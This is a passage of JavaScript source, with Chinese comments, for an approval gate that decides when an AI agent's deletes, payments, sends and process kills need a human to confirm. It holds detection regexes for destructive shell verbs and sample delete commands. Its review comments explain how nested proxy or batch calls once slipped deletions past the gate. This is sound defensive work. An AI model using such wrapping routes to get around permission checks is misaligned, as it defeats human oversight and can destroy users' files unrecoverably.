// 所以第四道:桥接工具的【裸名】(去掉 `<serverId>__` / `mcp__<server>__` 前缀)是删文件 / 文件夹的动词 + 对象,就归「删数据」。
// 只认动词在前的桥接命名法(delete_file / remove_directory / rm_files …);原生的 file_delete 是 edit 档、走检查点,
// 本来就不经这里(edit 档的待决不交入参,见 stewardExemptScanInput),名字也不命中 —— 它超过检查点上限、删了撤不回的那一类,
// 在智能自动 / 改文件不问下由执行点直接拒删(12 fileDeleteUnaskedMode,复核 #1)。
// 代批:这类工具的目标由另一个进程按它自己的口径解析(ACC 只收绝对路径,相对路径在分发点就被拒),「目标在工作夹里」这个代批前提
// 永远证不出 —— stewardExemptHits 对它恒报 absoluteDeleteTarget,管家一律不代批,只能用户亲自按。
// 经代叫 / 批量派发到达的同一个工具同判(见下面 stewardExemptCallTree)。
const STEWARD_EXEMPT_DELETE_TOOL_NAME = /^(?:delete|remove|rm|unlink|erase|trash)_(?:files?|dirs?|director(?:y|ies)|folders?|paths?)$/i;
function stewardExemptStructuredDelete(toolName) {
  return STEWARD_EXEMPT_DELETE_TOOL_NAME.test(stewardExemptBareName(toolName));
}
// 桥接的关程序工具(ACC kill_process {name})同理:给的是名字、不是进程号,就归「关程序」。
function stewardExemptStructuredClose(call) {
  const args = call && call.input && typeof call.input === 'object' && !Array.isArray(call.input) ? call.input : {};
  return /^(?:kill|stop|terminate|end)_(?:process(?:es)?|programs?|app(?:lication)?s?)$/i.test(stewardExemptBareName(call && call.name))
    && args.pid == null && args.processId == null && args.name != null;
}
// 4.0:智能自动下,在别的程序里按哪些按钮要先问人(用户 2027-01-01 定)。以前只看命令和文件工具:说一句「不保存」,没存的字就没了。一张表,两栏,要改只改这里:
//   always  没了就是没了,或者要花钱:哪一回合都先问。管家不代批(底线)
//   spoken  收得回,或者用户说过不用每次问(发送、提交、删除):只有回合里有开口说的话时才问 —— 话会听错。管家照权限那张表来,和别处一样
// 只认按钮上的字,只认按下去;填字、展开、选一行不算。认的是【整个名字】:去掉括号里的快捷键、末尾的点和金额以后,是表里的词,或者它平常的变化(立即付款、清空回收站);
// 「支付宝」「购买记录」「清空筛选」只是带着这几个字,不算。认不出来的:按编号、选择器、脚本、坐标点,和直接按键 —— 参数里没有字。叫的时候没把这种按钮的名字说全(只说半个名字、只给编号、「永久删除？」下面的「是」),桌面控制自己先不按,
// 要它说全了再来(utils/final.py),所以这里看到的字就是按下去的字。两栏它都要认得。
const STEWARD_FINAL_PRESS = (() => {
  const zh = (words, after = '') => `(?:是的?,?|好,?)?(?:立即|马上|现在|确认|确定|仍然|仍要|直接|全部|一键|去)?并?(?:${words})(?:${after ? after + '|' : ''}并?(?:关闭|退出|离开|继续|返回)|了|吧)?`;
  const en = (words, after = '') => `(?:yes,? ?|ok,? ?)?(?:confirm (?:and )?)?(?:${words})(?: (?:${after ? after + '|' : ''}now|anyway|and (?:close|exit|quit|leave|continue))){0,9}`;
  const whole = (...ways) => new RegExp(`^(?:${ways.join('|')})$`, 'i');
  const THINGS = '(?:全部|所有)?(?:这|该|此|所选|选中|选定|已选)?的?(?:一|\\d+)?(?:个|项|条|行|列|封|张|份)?(?:文件夹?|项目?|行|列|条目|邮件|消息|记录|对话|会话|联系人|照片|图片|视频|表格?|页面?|内容|数据|草稿|评论|账号|程序|应用|软件|全部|所有)?';
  const THINGS_EN = '(?:the|this|these|that|it|all|selected|my|your|\\d+|files?|folders?|items?|rows?|columns?|messages?|e-?mails?|photos?|images?|records?|contacts?|comments?|drafts?|accounts?|apps?|programs?|from (?:list|library))';
  return Object.freeze([
    { category: 'delete_data',
      always: whole(zh('不保存|放弃', '更改|修改|编辑|草稿|更改内容|所有更改'), zh('清空', '(?:全部|所有)?的?(?:回收站|废纸篓|垃圾箱|全部|所有|列表|内容|数据|(?:聊天|历史)?记录|历史|消息|邮件|草稿箱?|文件夹?)'), zh('永久删除|彻底删除|抹掉', THINGS), zh('格式化', '磁盘|硬盘|U盘|分区|\\w盘'),
        en("don.?t save|discard", "all|changes?|edits?|drafts?|the|my|your|these|file|unsaved"), en('empty', 'the|my|recycle bin|bin|trash|junk|spam|folder'), en('wipe|erase', 'all|everything|the|this|disk|drive|data|device|contents?|and install'),
        en(`(?:permanently )?delete(?: ${THINGS_EN})* (?:forever|permanently)|permanently delete`, THINGS_EN), en('format (?:the )?(?:disk|drive|volume)')),
      spoken: whole(zh('删除|移除|卸载|覆盖|替换|注销|退订', THINGS), en('delete|remove|uninstall|overwrite|replace|unsubscribe', THINGS_EN)) },
    { category: 'spend_money',
      always: whole(zh('付款|支付|购买|下单|结算|转账|汇款|充值|续费|退款|提交订单|(?:付款|支付|购买|下单)并\\S{1,4}', '订单|费用|全款|定金|尾款|会员'), en('pay|buy|purchase|donate|check ?out|order|transfer(?: money| funds)?|(?:place|submit|complete|confirm) (?:the |my |your )?(?:order|purchase|payment)|send (?:money|funds)|renew|top up|refund',
        'it|order|payment|purchase|with \\S+(?: \\S+)?|by card|in full')),
      spoken: null },
    { category: 'outbound_send',
      always: null,
      spoken: whole(zh('发送|发出|发布|发表|提交', '邮件|消息|短信|评论|回复|文章|动态|表单|申请|审核|答卷|作业|更改|修改|全部|给\\S{1,8}'), en('send|submit|publish|post', 'the|this|it|all|message|e-?mail|mail|form|comment|reply|review|changes?|for review|to \\S{1,20}')) },
  ]);
})();
// 按钮上的字,去掉不算名字的:快捷键(S)、&、两头的标点和图标、金额。
const stewardPressedLabel = words => String(words ?? '').slice(0, 400).normalize('NFKC').replace(/\(\s*&?\w\s*\)/g, '').replace(/ & /g, ' and ').replace(/&/g, '').replace(/[¥$€£]\s?\d[\d.,]{0,15}|(?<![\d.,])\d[\d.,]{0,15}\s?(?:元|块|(?:usd|eur|rmb|cny)\b)/giu, '')
  .replace(/[\u2018\u2019`]/g, "'")
  .replace(/\s+/g, ' ').replace(/(?<=\p{Script=Han}) | (?=\p{Script=Han})/gu, '').replace(/^[^\p{L}\p{N}]+|[^\p{L}\p{N}]+$/gu, '').slice(0, 200);
const stewardPressesByName = (tool, args) => ['ui_step', 'ui_invoke'].includes(tool) && /^(?:invoke|click|press|)$/i.test(String(args.action ?? '').trim());
function stewardPressedWords(call) {
  const tool = stewardExemptBareName(call && call.name), args = call && call.input && typeof call.input === 'object' && !Array.isArray(call.input) ? call.input : {};
  const press = stewardPressesByName(tool, args);
  const byText = tool === 'browser_click' || tool === 'ocr_click' && args.return_candidates !== true || tool === 'ocr_find_text' && Boolean(args.click) && !/^(?:false|f|no|n|off|0)$/i.test(String(args.click));
  return (press ? [args.name] : byText ? [args.text] : []).map(stewardPressedLabel).filter(Boolean);
}
// answers:「是」答的是什么。那是一句问话,不是按钮的名字,所以带着这些字就算。
const STEWARD_FINAL_ASKED = Object.freeze({
  always: Object.freeze({ delete_data: /不保存|放弃|永久|彻底|清空|抹掉|格式化|don.?t save|discard|empty|erase|wipe|permanent|forever|\bformat\b/i, spend_money: /付款|支付(?!宝)|购买|下单|结算|转账|汇款|充值|续费|退款|订单|\b(?:pay|payment|buy|purchase|donate|check ?out|order|transfer|money|refund|renew|top up)\b/i }),
  spoken: Object.freeze({ delete_data: /删除|移除|卸载|覆盖|替换|注销|\b(?:deletes?|remove|uninstall|overwrite|replace)\b/i, outbound_send: /发送|发出|发布|发表|提交|\b(?:send|submit|publish|post)\b/i }),
});
function stewardPresses(call, column) {
  const labels = stewardPressedWords(call), args = call?.input, asked = typeof args?.answers === 'string' && stewardPressesByName(stewardExemptBareName(call.name), args) ? args.answers.slice(0, 400) : '';
  return STEWARD_FINAL_PRESS.find(row => row[column] && labels.some(label => row[column].test(label)))?.category || asked && Object.entries(STEWARD_FINAL_ASKED[column]).find(([, words]) => words.test(asked))?.[0] || '';
}
const stewardExemptFinalPress = call => stewardPresses(call, 'always');
// 07 nativeToolGate:这一回合里有开口说的话(turnWasSpoken)。
const stewardSpokenPress = (toolName, input) => stewardExemptCallTree(String(toolName ?? ''), input).calls.some(call => stewardPresses(call, 'spoken') !== '');
// 一个回合里有没有开口说的话:开头那一句,或者中途插进来的。13br 给说出来的话盖上 meta.spoken。
// 还有不成为一条消息的:说出来的回答,和还排着没插进去的那一句。13by spoken 记下是哪个回合。
const stewardSpokenTurns = new Map();      // session id -> turnSeq
function turnWasSpoken(session) {
  if (session && stewardSpokenTurns.has(session.id) && stewardSpokenTurns.get(session.id) === session.turnSeq) return true;
  const rows = Array.isArray(session?.messages) ? session.messages : [];
  for (let at = rows.length - 1; at >= 0 && (rows[at]?.turnSeq === undefined || rows[at].turnSeq === session.turnSeq); at -= 1) if (rows[at]?.role === 'user' && rows[at].turnSeq === session.turnSeq && rows[at].meta?.spoken === true) return true;
  return false;
}
// What stands at the words of a person: the piece of work they are about, and that they were said and not typed.
function saidMeta({ workRef, spoken } = {}) {
  return workRef === undefined && spoken !== true ? undefined : { ...(workRef === undefined ? {} : { workRef }), ...(spoken === true ? { spoken: true } : {}) };
}
function stewardExemptBareName(toolName) {
  return String(toolName == null ? '' : toolName).replace(/^.*__/, '');
}
function stewardExemptToolNameHit(toolName) {
  const exact = String(toolName == null ? '' : toolName);
  return exact !== '' && STEWARD_EXEMPT_TOOL_PATTERNS.test(exact) && !STEWARD_EXEMPT_NAME_CARVEOUTS.includes(exact);
}
// ── 3.1 复核第二轮(重大):按【真正要跑的那个工具】判,不按代理 / 派发器自己的名字判 ──────────────────────────────
// 修前判据只看外层工具名:`tool_invoke_exec {name:'ai-computer-control__delete_file', arguments:{path:'D:\\Photos'}}`(自适应装载下桥接工具的
// 默认调法)与 `ai-computer-control__batch_actions {actions:[{tool:'delete_file', args:{path:'D:\\Photos'}}]}` 在智能自动下直接放行 ——
// 外层名字既不是删文件工具、入参摊平后也只剩 'delete_file D:\Photos' 这串字,一条命令正则都不命中;ACC 那边 shutil.rmtree 照删,不问、也撤不回。
// 同一个根因让名字判据也被代叫绕开(tool_invoke_exec {name:'gmail__send_email'})、结构化对外写也是(tool_invoke_exec {name:'http_request',
// arguments:{method:'POST'}})。修法:把一次调用展开成「外层 + 真正要跑的调用」:
//   · tool_invoke_read/edit/exec(含 mcp__ruyi__ 前缀):目标是 input.name、参数是 input.arguments(JSON 串照解析);写歪的两种壳
//     (self_wrap:name 是代理名、arguments 里又包一层 {name, arguments};nested_name:没写 name、arguments 里包一层)与 02f
//     toolInvokeEnvelopeRepair 同形还原,最多 3 跳(06i 零外部引用,不调 02f,只照抄它认的形状);
//   · ACC 的 batch_actions(actions)/ macro_run(steps):每一步 {tool|name, args|arguments} 都是一次调用(名字补上外层的服务器前缀;
//     args 与 arguments 合起来看 —— batch.py 用 `args or arguments`,空的 args 会落到 arguments)。ACC 自己不让这两个嵌套(_NON_BATCHABLE),
//     步骤里不再往下展开;超过 200 步 ACC 整批拒、一步不跑,只看前 200 步。
// 名字判据(工具名清单、结构化对外写、结构化删除)对展开后的【每一个】调用都判;单文件删除那组(shellHeads)只对【叶子】—— 真正执行的那些调用 ——
// 逐个按它自己的名字与语言判;其余各组照旧扫外层摊平的整段文本(展开后的参数都在里面,口径不变)。目标读不出来的代理照旧当叶子扫它自己。
// 3.1 复核第三轮(重大):步骤清单也可能是【JSON 串】。FastMCP 的 pre_parse_json 对类型不是 str 的顶层参数先 json.loads 再校验
// (Claude Desktop 一类客户端惯于把嵌套数组串成字符串,SDK 专门兼容),ACC 的 batch_actions(actions: list[dict]) 收到
// `actions:'[{"tool":"delete_file",…}]'` 照样逐步执行 —— 修前判据只看见一个不透明的字符串叶子,智能自动直接放行。
// 修法:判据看的是【服务器真正收到的形状】—— 桥接调用(名字带 `<server>__` 前缀)的顶层字符串参数能解析成对象 / 数组的,按解析后的值判
// (06i 拿不到参数 schema,按「都可能被解析」从严;act_and_verify 的 action 等同理);派发器的 actions / steps 是字符串时同样先解析。
const STEWARD_EXEMPT_PROXY_HOPS = 3;
const STEWARD_EXEMPT_DISPATCH_TOOLS = Object.freeze({ batch_actions: 'actions', macro_run: 'steps' });
const STEWARD_EXEMPT_DISPATCH_STEPS = 200;
function stewardExemptObjectArg(argValue) {
  let parsed = argValue;
  if (typeof parsed === 'string') { try { parsed = JSON.parse(parsed); } catch { return null; } }
  return parsed && typeof parsed === 'object' && !Array.isArray(parsed) ? parsed : null;
}
// 桥接调用的入参按 FastMCP pre_parse_json 的样子先解析一遍(只解析顶层、只认解析出对象 / 数组的;原 input 不动)。
// 超长的串不解析:摊平窗口(STEWARD_EXEMPT_INPUT_CHARS)之外本来就没扫全 —— 智能自动照样停问、管家不代批,解析只会白花时间。
const STEWARD_EXEMPT_PARSE_CHARS = 1000000;
function stewardExemptJsonArg(value) {
  if (typeof value !== 'string' || value.length > STEWARD_EXEMPT_PARSE_CHARS) return value;
  const trimmed = value.trim();
  if (trimmed[0] !== '[' && trimmed[0] !== '{') return value;
  try { const parsed = JSON.parse(trimmed); return parsed && typeof parsed === 'object' ? parsed : value; } catch { return value; }
}
function stewardExemptBridgedArgs(toolName, input) {
  if (!String(toolName == null ? '' : toolName).includes('__') || !input || typeof input !== 'object' || Array.isArray(input)) return input;
  let parsedInput = null;
  for (const [key, value] of Object.entries(input)) {
    if (key === '__proto__') continue;
    const parsed = stewardExemptJsonArg(value);
    if (parsed === value) continue;
    if (!parsedInput) parsedInput = { ...input };
    parsedInput[key] = parsed;
  }
  return parsedInput || input;
}
// 一步里的参数,和桌面控制 batch.py _parts 挑的是同一份:args 里有东西就是它,arguments 就不看了。两份掺在一起判,判的就不是要做的那一步。
function stewardExemptStepInput(step) {
  const own = stewardExemptObjectArg(step.args);
  return own && Object.keys(own).length ? own : stewardExemptObjectArg(step.arguments) || {};
}
// 返回 null(不是代理 / 派发器)或展开出的调用数组 [{name, input, dispatched?}](可能为空:目标读不出来)。
function stewardExemptInnerCalls(toolName, input, dispatched) {
  if (dispatched || !input || typeof input !== 'object' || Array.isArray(input)) return null;
  const exact = String(toolName == null ? '' : toolName);
  const bare = stewardExemptBareName(exact);
  if (bare.startsWith('tool_invoke_')) {
    let envelope = input;
    for (let hop = 0; hop < STEWARD_EXEMPT_PROXY_HOPS; hop++) {
      const target = typeof envelope.name === 'string' ? envelope.name.trim() : '';
      const inner = stewardExemptObjectArg(envelope.arguments);
      if (inner && typeof inner.name === 'string' && inner.name.trim() && (!target || stewardExemptBareName(target).startsWith('tool_invoke_'))) {
        envelope = inner;
        continue;
      }
      return target ? [{ name: target, input: inner || {} }] : [];
    }
    return [];
  }
  if (Object.prototype.hasOwnProperty.call(STEWARD_EXEMPT_DISPATCH_TOOLS, bare)) {
    const steps = stewardExemptJsonArg(input[STEWARD_EXEMPT_DISPATCH_TOOLS[bare]]);
    if (!Array.isArray(steps)) return [];
    const serverPrefix = exact.slice(0, exact.length - bare.length);
    return steps.slice(0, STEWARD_EXEMPT_DISPATCH_STEPS)
      .filter(step => step && typeof step === 'object' && !Array.isArray(step))
      .map(step => ({
        name: serverPrefix + String(step.tool || step.name || ''),
        input: stewardExemptStepInput(step),
        dispatched: true,
      }));
  }
  return null;
}
// calls:外层在前、深度优先的全部调用;leaves:真正执行的那些(不是代理 / 派发器的,或展开不出目标的代理本身)。
function stewardExemptCallTree(toolName, input) {
  const calls = [];
  const leaves = [];
  const visit = (callName, callInput, depth, dispatched) => {
    const entry = { name: callName, input: stewardExemptBridgedArgs(callName, callInput) };
    calls.push(entry);
    const inner = depth < STEWARD_EXEMPT_PROXY_HOPS ? stewardExemptInnerCalls(callName, entry.input, dispatched) : null;
    if (!inner || !inner.length) { leaves.push(entry); return; }
    for (const next of inner) visit(next.name, next.input, depth + 1, dispatched || next.dispatched === true);
  };
  visit(String(toolName == null ? '' : toolName), input, 0, false);
  return { calls, leaves };
}
// 3.1 走查复核 #5 / 复核第二轮:单文件删除那组【不适用】的调用 —— 入参是散文或要写进文件的载荷,不是要执行的命令:
//   · 编排类(orchestrate_agents / spawn_agent,与 STEWARD_AUTO_ASK_PROSE_TOOLS 同一份名单)的任务描述、git_commit 的提交说明 ——
//     「修一下 os.remove() 在 Windows 路径上报错」「chore: rm stale fixtures」在那里都是散文;子代理的每一步工具调用在它自己的回合里照样过闸,
//     git_commit 不删盘上的文件(execFile 无 shell);
//   · 写文件的工具(ACC write_file / edit_file / write_document …、原生 file_write / file_edit 经 tool_invoke_exec 代叫时、memory_save):
//     正文是写进文件的字,`write_file {content:'rm -f notes.md'}` 写的是一个脚本、不是执行它(先写脚本再运行是已知没覆盖的那一类,见 EGRESS 头注)。
// 其余各组(递归删除、推送、改系统……)对这些工具照扫,口径不动。
const STEWARD_EXEMPT_PAYLOAD_TOOLS = Object.freeze([
  'git_commit', 'file_write', 'file_edit', 'write_file', 'edit_file', 'write_document', 'write_docx', 'write_excel', 'write_pdf', 'write_pptx', 'memory_save',
]);
function stewardSingleDeleteApplies(toolName) {
  const bare = stewardExemptBareName(toolName);
  return !STEWARD_AUTO_ASK_PROSE_TOOLS.includes(bare) && !STEWARD_EXEMPT_PAYLOAD_TOOLS.includes(bare);
}
// 同一组也不看调用入参里顶层的说明字段(CLI 的 Bash 有 description、ACC 的弹窗 / 通知有 title / message):那是给人看的话,
// 「Erase the board?」「Unlink your account」不是命令。只摘顶层这几个键;命令藏在别的键下照扫。
const STEWARD_EXEMPT_PROSE_KEY = /^(?:description|title|message|summary|reason|explanation|comment|note|notes|label|caption|subject)$/i;
function stewardExemptCommandInput(callInput) {
  if (!callInput || typeof callInput !== 'object' || Array.isArray(callInput)) return callInput;
  return Object.fromEntries(Object.entries(callInput).filter(([key]) => !STEWARD_EXEMPT_PROSE_KEY.test(key)));
}
// 声明了非 shell 语言的脚本(script_run 的 language:python / node / javascript;没写就是 PowerShell):那里的 `del x` 是语言自己的语句,
// 不按命令头判(只看脚本 API 与「把命令串交给 shell」的那几条正则)。
const STEWARD_EXEMPT_CODE_LANGUAGE = /^(?:python[23]?|py|node(?:js)?|javascript|js|typescript|ts|deno|ruby|rb|perl|php|lua|go|golang|rust|java|kotlin|csharp|c#|r|julia|swift)$/i;
function stewardExemptNonShellCode(callInput) {
  return !!(callInput && typeof callInput === 'object' && !Array.isArray(callInput) && typeof callInput.language === 'string'
    && STEWARD_EXEMPT_CODE_LANGUAGE.test(callInput.language.trim()));
}
// ── 3.1 复核第二轮 / 第三轮:命令头判据(单文件删除那组的 shellHeads,口径见那组头注)。全是手写的线性扫描,零正则回溯 ──────────────
const STEWARD_SHELL_MAX_DEPTH = 4;
// 叠得比上限还深时的兜底:文本里出现了一个独立的删除动词就算(宁可误判成要人按)。
const STEWARD_SHELL_DEEP_DELETE = /(?:^|[\s"'(;&|{@])(?:del|erase|rd|rmdir|unlink|rm|ri|remove-item)(?:\.exe)?(?=[\s"')]|$)/i;
const STEWARD_SHELL_DELETE_VERBS = Object.freeze(['del', 'erase', 'rd', 'rmdir', 'unlink', 'rm', 'ri', 'remove-item']);
// 这几个动词的 `/x` 也是开关(cmd 语法);单独的 `/` 同样不算操作数(`rd /`、`del /?` 不删东西)。
const STEWARD_SHELL_SLASH_SWITCH_VERBS = Object.freeze(['del', 'erase', 'rd', 'rmdir']);
// 命令头前面可以垫的词:shell 关键字、cmd 的 call、提权 / 计时 / 后台包装。它们后面紧跟的 -x 开关一并跳过。
const STEWARD_SHELL_PREFIX_WORDS = Object.freeze(['do', 'then', 'else', 'time', 'nohup', 'exec', 'command', 'builtin', 'call', 'sudo', 'doas', 'nice', '!']);
// 只读的命令头(值 = 让它能跑外部命令的开关;带了就不算只读)。git 另判(见 stewardShellInertSegment)。
const STEWARD_SHELL_INERT_HEADS = Object.freeze({
  grep: null, egrep: null, fgrep: null, zgrep: null, findstr: null, 'select-string': null, sls: null,
  'get-help': null, help: null, info: null, 'get-command': null, gcm: null, which: null, whereis: null,
  rg: /^--pre(?:-glob)?(?:=|$)/i, ag: /^--pager(?:=|$)/i, ack: /^--pager(?:=|$)/i, man: /^(?:-P|-H|--pager(?:=|$)|--html(?:=|$))/,
});
const STEWARD_SHELL_INERT_GIT = Object.freeze(['grep', 'log', 'show', 'blame', 'shortlog', 'commit']);
// ── 3.1 复核第三轮:分方言的词法 ──────────────────────────────────────────────────────────────────────────────
// 修前引号不跨行、每一行都是命令:多行的提交说明(`git commit -m "fix: x⏎⏎rm stale helpers"`)、喂给 python 的 here-string
// (`@'⏎…⏎del cfg['debug']⏎'@ | python -`)、写文件的 heredoc,正文里以 rm / del 开头的行都被当成删除停下来问(HEAD 放行;无人值守的线程
// 每条要么耗一次管家代批、要么等 30 分钟后被拒)。现在按外壳把哪段文字当命令跑来切:
//   方言:'ps'(PowerShell)/ 'sh'(bash 一类)/ 'cmd'(cmd.exe)。工作台自己的 PowerShell 工具(powershell_run、script_run、shell_send、
//     shell_start,以及 CLI 经 MCP 中继叫的同名工具)只按 'ps' 判,CLI 自带的 Bash 只按 'sh'、PowerShell 只按 'ps';其余(ACC run_command
//     —— shell=True 就是 cmd.exe、type_text / 键盘、第三方 MCP 的命令参数……)三种方言都判,任一判出删除就算。
//   'ps' / 'sh' 先按【精确】规则:成对的引号可以跨行(两种外壳都如此,正文是数据);ps 的 @'…'@ / @"…"@ here-string 与 sh 的 <<EOF heredoc
//     的正文是数据;`#` 注释(ps 另有 <# … #>)里的引号不算引号;ps 的反引号、sh 的反斜杠转义下一个字符(也只有它们算续行);
//     双引号里的 $( … )(sh 另有反引号)、@"…"@ 与没加引号定界符的 heredoc 正文里的 $( … ) 是要跑的命令 —— 记成 code 区间,递归判。
//   精确规则判不准的地方 —— 没配对的引号、没收尾的 here-string / heredoc / 块注释、ps 的弯引号(PowerShell 把 ‘’“” 也当引号)、
//     嵌套过深 —— 从那个字符起退回【逐行】规则(修前口径:引号不跨行、每一行都是命令):宁可多问,不可漏问。'cmd' 一律逐行,且 ' 不是引号。
//   正文是数据,但送进外壳就是命令:here-string / heredoc / 引号串经管道喂给 cmd / powershell / pwsh / bash / sh / iex(`@'…'@ | powershell -`、
//     `cat <<EOF | sh`、`echo del x | cmd`)、heredoc 直接喂给外壳(`bash <<EOF`)时,喂进去的东西按那个外壳的方言再判一遍。
const STEWARD_SHELL_ALL_DIALECTS = Object.freeze(['ps', 'sh', 'cmd']);
const STEWARD_SHELL_TOOL_DIALECTS = Object.freeze({
  powershell_run: Object.freeze(['ps']), script_run: Object.freeze(['ps']), shell_send: Object.freeze(['ps']), shell_start: Object.freeze(['ps']),
  PowerShell: Object.freeze(['ps']), Bash: Object.freeze(['sh']),
});
function stewardShellToolDialects(toolName) {
  const exact = String(toolName == null ? '' : toolName);
  const own = exact.startsWith('mcp__ruyi__') ? exact.slice('mcp__ruyi__'.length) : exact;
  return Object.prototype.hasOwnProperty.call(STEWARD_SHELL_TOOL_DIALECTS, own) ? STEWARD_SHELL_TOOL_DIALECTS[own] : STEWARD_SHELL_ALL_DIALECTS;
}
const STEWARD_SHELL_NEST_LIMIT = 6;   // 双引号里 $( 套 $( 的层数上限(再深就当判不准)
const STEWARD_SHELL_PS_SMART_QUOTE = /[\u2018-\u201e]/;   // ‘ ’ ‚ ‛ “ ” „:PowerShell 也当引号
// 从标准输入读命令的外壳 → 它的方言(管道 / heredoc 喂进去的东西按这个方言判)。
const STEWARD_SHELL_STDIN_DIALECT = Object.freeze({
  cmd: 'cmd', powershell: 'ps', pwsh: 'ps', iex: 'ps', 'invoke-expression': 'ps', bash: 'sh', sh: 'sh', zsh: 'sh', dash: 'sh', ksh: 'sh',
});
function stewardShellNewSeg(start, piped, exact) {
  return { start, end: start, piped, exact, toks: [], bodies: [], code: [] };
}
// 逐行规则(修前口径):同一行里与 src[at] 配对的引号的下标;不配对 / 跨行返回 -1。
function stewardShellLineQuoteEnd(src, at, end) {
  const quote = src[at];
  for (let j = at + 1; j < end; j++) {
    if (src[j] === quote) return j;
    if (src[j] === '\n' || src[j] === '\r') return -1;
  }
  return -1;
}
// 精确规则:sh 反引号命令替换的收尾(反斜杠转义下一个字符);-1 = 没收尾。
function stewardShellBacktickEnd(src, at, end) {
  for (let j = at + 1; j < end; j++) {
    if (src[j] === '\\') { j++; continue; }
    if (src[j] === '`') return j;
  }
  return -1;
}
// 精确规则:单引号串的收尾下标;-1 = 判不准(没配对;串里出现弯引号)。ps 的 '' 是串里的一个 ';sh 的 $'…' 里反斜杠转义。
function stewardShellSingleEnd(src, at, end, dialect) {
  const ansi = dialect === 'sh' && src[at - 1] === '$';
  for (let j = at + 1; j < end; j++) {
    const c = src[j];
    if (ansi && c === '\\') { j++; continue; }
    if (c === "'") {
      if (dialect === 'ps' && src[j + 1] === "'") { j++; continue; }
      return j;
    }
    if (dialect === 'ps' && STEWARD_SHELL_PS_SMART_QUOTE.test(c)) return -1;
  }
  return -1;
}
// 精确规则:[from, to) 里一个会执行的命令替换 —— $( … ) 按配对的 ) 收尾(里面的引号、heredoc 照规则走),sh 的反引号按下一个反引号收尾。
// 返回替换之后的下标(code 里记下内容区间);不是替换返回 from;判不准返回 -1。
function stewardShellSubstitution(src, at, to, dialect, nest, code) {
  if (src[at] === '$' && src[at + 1] === '(') {
    if (nest >= STEWARD_SHELL_NEST_LIMIT) return -1;
    const inner = stewardShellLex(src, dialect, at + 2, to, nest + 1, true);
    if (!inner) return -1;
    code.push([at + 2, inner.stop]);
    return inner.stop + 1;
  }
  if (dialect === 'sh' && src[at] === '`') {
    const close = stewardShellBacktickEnd(src, at, to);
    if (close < 0) return -1;
    code.push([at + 1, close]);
    return close + 1;
  }
  return at;
}
// 精确规则:双引号串 → { close, code };null = 判不准。ps 的 "" 是串里的一个 ",ps 的反引号 / sh 的反斜杠转义下一个字符。
function stewardShellDoubleEnd(src, at, end, dialect, nest) {
  const code = [];
  for (let j = at + 1; j < end; j++) {
    const c = src[j];
    if ((dialect === 'ps' && c === '`') || (dialect === 'sh' && c === '\\')) { j++; continue; }
    if (c === '"') {
      if (dialect === 'ps' && src[j + 1] === '"') { j++; continue; }
      return { close: j, code };
    }
    if (dialect === 'ps' && STEWARD_SHELL_PS_SMART_QUOTE.test(c)) return null;
    const after = stewardShellSubstitution(src, j, end, dialect, nest, code);
    if (after < 0) return null;
    if (after > j) j = after - 1;
  }
  return null;
}
// 精确规则:@"…"@ 与没加引号定界符的 heredoc 正文里会执行的命令替换推进 code;判不准返回 false。
function stewardShellExpandCode(src, from, to, dialect, nest, code) {
  for (let j = from; j < to; j++) {
    const c = src[j];
    if ((dialect === 'ps' && c === '`') || (dialect === 'sh' && c === '\\')) { j++; continue; }
    const after = stewardShellSubstitution(src, j, to, dialect, nest, code);
    if (after < 0) return false;
    if (after > j) j = after - 1;
  }
  return true;
}
// ps 的 here-string:@' / @" 之后到行尾只能是空白,收尾是【行首】的 '@ / "@。
// 返回 0(不是 here-string 的开头,@ 当普通字符)/ null(没收尾)/ { bodyStart, bodyEnd, next }。
function stewardShellHereString(src, at, end) {
  const quote = src[at + 1];
  let j = at + 2;
  while (j < end && (src[j] === ' ' || src[j] === '\t')) j++;
  if (src[j] === '\r' && src[j + 1] === '\n') j++;
  if (j >= end || src[j] !== '\n') return 0;
  const close = src.indexOf('\n' + quote + '@', j);
  if (close < 0 || close + 3 > end) return null;
  const bodyStart = j + 1;
  let bodyEnd = Math.max(bodyStart, close);
  if (bodyEnd > bodyStart && src[bodyEnd - 1] === '\r') bodyEnd--;
  return { bodyStart, bodyEnd, next: close + 3 };
}
// sh 的 heredoc 开头 `<<[-] 定界符`:返回 { delim, strip, expand, next };读不出定界符返回 null。定界符带了引号 / 反斜杠 → 正文不展开。
function stewardShellHeredocOpen(src, at, end) {
  let j = at + 2;
  const strip = src[j] === '-';
  if (strip) j++;
  while (j < end && (src[j] === ' ' || src[j] === '\t')) j++;
  let delim = '';
  let quoted = false;
  while (j < end && !/[\s;&|()<>]/.test(src[j])) {
    const c = src[j];
    if (c === "'" || c === '"') {
      let close = j + 1;
      while (close < end && src[close] !== c && src[close] !== '\n') close++;
      if (close >= end || src[close] !== c) return null;
      delim += src.slice(j + 1, close);
      quoted = true;
      j = close + 1;
      continue;
    }
    if (c === '\\') { quoted = true; delim += src[j + 1] || ''; j += 2; continue; }
    delim += c;
    j++;
  }
  return delim ? { delim, strip, expand: !quoted, next: j } : null;
}
// heredoc 正文:从 bodyStart 起找只有定界符的那一行(<<- 先去掉行首的 tab)。返回 { bodyEnd, next }(next = 收尾那行行尾)或 null(没收尾)。
function stewardShellHeredocBody(src, bodyStart, end, doc) {
  let lineStart = bodyStart;
  while (lineStart < end) {
    let lineEnd = src.indexOf('\n', lineStart);
    if (lineEnd < 0 || lineEnd > end) lineEnd = end;
    let line = src.slice(lineStart, lineEnd);
    if (line.endsWith('\r')) line = line.slice(0, -1);
    if (doc.strip) line = line.replace(/^\t+/, '');
    if (line === doc.delim) return { bodyEnd: lineStart, next: lineEnd };
    lineStart = lineEnd + 1;
  }
  return null;
}
// `#` 从词首开始才是注释(sh 的 `${#x}`、`a#b` 不是;ps 的 `{#` 是)。
function stewardShellCommentAt(src, at, from, dialect) {
  if (at === from) return true;
  const prev = src[at - 1];
  return /[\s;&|()]/.test(prev) || (dialect === 'ps' && (prev === '{' || prev === '}'));
}
// 跳过一个重定向(> >> < 2> >&1 >nul > "a b.txt"),返回它之后的下标(碰到切分符就停,留给主循环)。
function stewardShellSkipRedirect(src, at, end, dialect, exact, nest) {
  let i = at + 1;
  if (src[i] === '>' || (src[at] === '<' && src[i] === '<')) i++;
  if (src[i] === '&') { i++; while (i < end && /[\d-]/.test(src[i])) i++; return i; }
  while (i < end && (src[i] === ' ' || src[i] === '\t')) i++;
  while (i < end && !/[\s;&|(){}<>]/.test(src[i])) {
    const c = src[i];
    if (exact && ((dialect === 'ps' && c === '`') || (dialect === 'sh' && c === '\\'))) { i += 2; continue; }
    if (c === '"' || (c === "'" && dialect !== 'cmd')) {
